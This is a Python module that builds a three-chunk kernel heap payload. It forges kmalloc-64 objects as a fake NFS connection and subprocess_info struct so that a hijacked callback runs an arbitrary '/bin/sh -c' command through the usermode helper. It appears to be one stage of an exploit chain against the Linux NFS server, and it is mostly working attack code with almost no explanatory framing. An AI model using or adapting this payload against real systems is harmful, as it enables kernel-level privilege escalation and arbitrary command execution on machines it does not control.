# Generalized three-chunk UMH payload for the blocked-target chain.
# Derived from experiments/tf_callback_model.build_payload (same byte layout);
# see agents/lead/README-blocked.md.
import struct

CN = 64
U_OFF = 0x18
SI_COMPLETE, SI_PATH, SI_ARGV, SI_ENVP = 0x00, 0x08, 0x10, 0x18
SI_WAIT, SI_RETVAL, SI_INIT, SI_CLEANUP, SI_DATA = 0x20, 0x24, 0x28, 0x30, 0x38
UMH_WAIT_PROC = 2


def build_payload3(A, S, T, cb, sh, cmd, links="self", stamp=0x5A5A,
                   wait=UMH_WAIT_PROC, probe_ngroups=2, sh_in_chunk=False):
    """Generalisation of fin_quill/tf_callback_model build_payload to three
    ARBITRARY known 64-byte chunk addresses A, S, T (they need not be
    consecutive).  All absolute references inside the chunks use S/T, so a
    blocked-target chain can use any three freeable kmalloc-64 chunks whose
    addresses it learned (leaked conns/names), instead of a contiguous
    triplet.  Layouts are byte-identical to build_payload except for the
    pointers that name S and T."""
    """Three 64-byte OPEN owner names for the chunks A, A+0x40, A+0x80.

    A       fake conn + subprocess_info head (work.data/entry/func are never
            read when the function is called directly -- checked below)
    S       path/argv/envp/wait/init/cleanup/data
    T       argv[], "-c", tag byte, cmd

    `links` = "self" (u->next = u->prev = A+0x18: no xprt address needed) or a
    (next, prev) tuple of real list pointers (head = xpt+0x1e0, singleton).

    Bytes 0x00..0x0F of chunk A (cn_persession) are dead on this path, so they
    always carry a groups_equal() probe stamp: ngroups at +4, sorted gid words
    from +8 (nfs4state.c:2374 reads G+4 and G+8..G+8+4*ngroups).
    """
    if not isinstance(cmd, bytes):
        cmd = cmd.encode()
    if b"\0" in cmd:
        raise ValueError("NUL byte in the command")
    if A & 0x3F:
        raise ValueError("A must be 64-byte aligned")
    if probe_ngroups < 0 or probe_ngroups > 14:
        raise ValueError("probe_ngroups must be in 0..14")
    if (A | S | T) & 0x3F:
        raise ValueError("A, S, T must be 64-byte aligned")
    U = A + U_OFF
    nxt, prv = (U, U) if links == "self" else (links[0], links[1])

    p = bytearray(CN)
    p[0x00:0x04] = (0).to_bytes(4, "little")            # cn_persession.next lo
    p[0x04:0x08] = probe_ngroups.to_bytes(4, "little")  # == ngroups for a probe
    for i in range(probe_ngroups):
        v = 0x1000 + ((stamp >> (8 * min(i, 3))) & 0xFF) + i * 0x100
        p[0x08 + 4 * i:0x0C + 4 * i] = v.to_bytes(4, "little")
    p[0x10:0x18] = (0).to_bytes(8, "little")            # cn_xprt = 0
    p[0x18:0x20] = nxt.to_bytes(8, "little")            # u.list.next
    p[0x20:0x28] = prv.to_bytes(8, "little")            # u.list.prev
    p[0x28:0x30] = cb.to_bytes(8, "little")             # u.callback
    p[0x30:0x38] = (0).to_bytes(8, "little")            # cn_session / work.func
    p[0x38:0x40] = (0).to_bytes(8, "little")            # cn_flags / complete

    s = bytearray(CN)
    s[0x00:0x08] = sh.to_bytes(8, "little")             # path
    s[0x08:0x10] = T.to_bytes(8, "little")              # argv
    s[0x10:0x18] = (T + 0x18).to_bytes(8, "little")     # envp = {NULL} @T+0x18
    s[0x18:0x1C] = wait.to_bytes(4, "little")           # sub_info->wait
    s[0x1C:0x20] = (0).to_bytes(4, "little")            # sub_info->retval
    s[0x20:0x28] = (0).to_bytes(8, "little")            # init = NULL
    s[0x28:0x30] = (0).to_bytes(8, "little")            # cleanup = NULL
    s[0x30:0x38] = (0).to_bytes(8, "little")            # data = NULL
    s[0x38:0x3C] = ((stamp ^ 0xA5A5A5A5) & 0xFFFFFFFF).to_bytes(4, "little")

    t = bytearray(CN)
    t[0x00:0x08] = sh.to_bytes(8, "little")             # argv[0]
    t[0x08:0x10] = (T + 0x08).to_bytes(8, "little")     # argv[1] = "-c"
    t[0x10:0x18] = (T + 0x10).to_bytes(8, "little")     # argv[2] = cmd @+0x24
    t[0x18:0x20] = (0).to_bytes(8, "little")            # argv[3] = NULL
    t[0x20:0x23] = b"-c\0"
    t[0x23:0x24] = bytes([(stamp & 0xFF) or 0xA5])   # NON-zero tag byte
    if sh_in_chunk:
        if 0x24 + len(cmd) + 1 > 0x30:
            raise ValueError("cmd too long for the in-chunk \"/bin/sh\" "
                             "(%d, max 11)" % len(cmd))
        t[0x30:0x38] = b"/bin/sh\0"
    elif 0x24 + len(cmd) + 1 > CN:
        raise ValueError("cmd too long (%d, max %d)" % (len(cmd), CN - 0x25))
    t[0x24:0x24 + len(cmd)] = cmd
    return bytes(p), bytes(s), bytes(t)



def decode(m, A):
    """subprocess_info fields at chunk A (m = the 64 bytes at A)."""
    def q(o):
        return struct.unpack_from("<Q", m, o)[0]
    def d(o):
        return struct.unpack_from("<I", m, o)[0]
    u = U_OFF
    return dict(complete=q(u + SI_COMPLETE), path=q(u + SI_PATH),
                argv=q(u + SI_ARGV), envp=q(u + SI_ENVP),
                wait=d(u + SI_WAIT), retval=d(u + SI_RETVAL),
                init=q(u + SI_INIT), cleanup=q(u + SI_CLEANUP),
                data=q(u + SI_DATA), links=(q(u), q(u + 8)), cb=q(u + 0x10))
